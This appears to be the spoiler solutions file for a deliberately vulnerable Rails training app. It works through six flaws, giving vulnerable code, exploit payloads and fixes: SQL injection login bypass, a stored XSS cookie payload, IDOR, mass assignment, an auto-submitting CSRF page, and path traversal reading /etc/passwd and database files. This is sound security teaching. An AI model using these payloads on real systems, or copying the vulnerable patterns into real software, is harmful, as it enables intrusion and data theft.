# 🔓 Solutions (spoilers!)

All examples assume the app runs at `http://localhost:3000`.

---

## 1. SQL Injection: login bypass

**Where:** `app/controllers/sessions_controller.rb#create`

```ruby
User.where("username = '#{params[:username]}' AND password = '#{params[:password]}'").first
```

**Exploit:** on the login page enter

- Username: `admin' OR '1'='1`
- Password: anything

The query becomes `username = 'admin' OR ('1'='1' AND password = 'x')`, which matches the admin row.
You are now logged in as **admin**. Visit `/admin` to get `FLAG{admin_panel_reached}` and every user's plaintext password.

> Note: `admin' --` causes a 500 error, because Rails appends `ORDER BY ... LIMIT 1`
> after the comment. The development error page shows the full SQL, which helps you craft a payload.

**Fix:** `user = User.find_by(username: params[:username])`, then compare a hashed password (`has_secure_password` / bcrypt).

---

## 2. Stored Cross-Site Scripting (XSS)

**Where:** `app/views/notes/show.html.erb`

```erb
<%= raw comment.body %>
```

**Exploit:** post a comment on any public note:

```html
<img src=x onerror="alert(document.cookie)">
```

Every user who opens that note runs the script.

**Fix:** use `<%= comment.body %>` (auto-escaped), or `sanitize(comment.body)` with an allow-list.

---

## 3. Insecure Direct Object Reference (IDOR)

**Where:** `app/controllers/notes_controller.rb#set_note`

```ruby
@note = Note.find(params[:id])
```

**Exploit:** log in as `bob`, then visit `/notes/1`. That's the admin's *private* note with
`FLAG{idor_private_admin_note}`. You can also edit (`/notes/1/edit`) or delete other users' notes
by sending requests directly.

**Fix:** scope lookups: `current_user.notes.find(params[:id])` for edit/update/destroy, and for
`show` allow only the owner's notes or public notes.

---

## 4. Mass Assignment: privilege escalation

**Where:** `app/controllers/users_controller.rb#update`

```ruby
@user.update(params.require(:user).permit!)
```

**Exploit:** intercept the "Edit profile" request in Burp (or edit the form in DevTools) and add `user[admin]=1`:

```bash
curl -b "<your session cookie>" -X PATCH -d "user[admin]=1" http://localhost:3000/profile
```

Your account is now an admin and `/admin` shows `FLAG{admin_panel_reached}`.

**Fix:** `params.require(:user).permit(:email, :bio, :password)`.

---

## 5. Cross-Site Request Forgery (CSRF)

**Where:** `app/controllers/application_controller.rb`

```ruby
skip_forgery_protection
```

**Exploit:** save this as `attacker.html` in an empty folder, run `python3 -m http.server 8000`
in that folder, and open `http://localhost:8000/attacker.html` while you're logged into the app:

```html
<form id="f" action="http://localhost:3000/profile" method="POST">
  <input name="user[bio]"   value="Hacked via CSRF">
  <input name="user[admin]" value="1">
</form>
<script>document.getElementById('f').submit()</script>
```

The victim's profile changes without their consent. Combined with #4, this also makes them admin.

> Why it works: `localhost:8000` and `localhost:3000` count as the *same site* for SameSite cookies,
> so the `Lax` session cookie is sent. With no CSRF token check, the request is accepted.

**Fix:** delete `skip_forgery_protection` (Rails enables `protect_from_forgery with: :exception` by default)
and keep `<%= csrf_meta_tags %>` in the layout.

---

## 6. Path Traversal: arbitrary file read

**Where:** `app/controllers/documents_controller.rb#download`

```ruby
path = File.join(DOCS_DIR, params[:file].to_s)
send_file path
```

**Exploits:**

```
/documents/download?file=../secret/flag.txt          → FLAG{path_traversal_escaped_shared_docs}
/documents/download?file=../config/database.yml
/documents/download?file=../db/development.sqlite3   → the whole database
/documents/download?file=../../../../../../etc/passwd
```

**Fix:** only allow known file names, e.g.

```ruby
name = File.basename(params[:file].to_s)
path = DOCS_DIR.join(name)
return head :not_found unless Dir.children(DOCS_DIR).include?(name)
```

---

## Bonus findings (not counted in the 6)

- Passwords are stored in **plaintext** (visible on `/admin` and through the DB download).
- The development error pages leak SQL and stack traces.
- No rate limiting on login (brute force is possible).
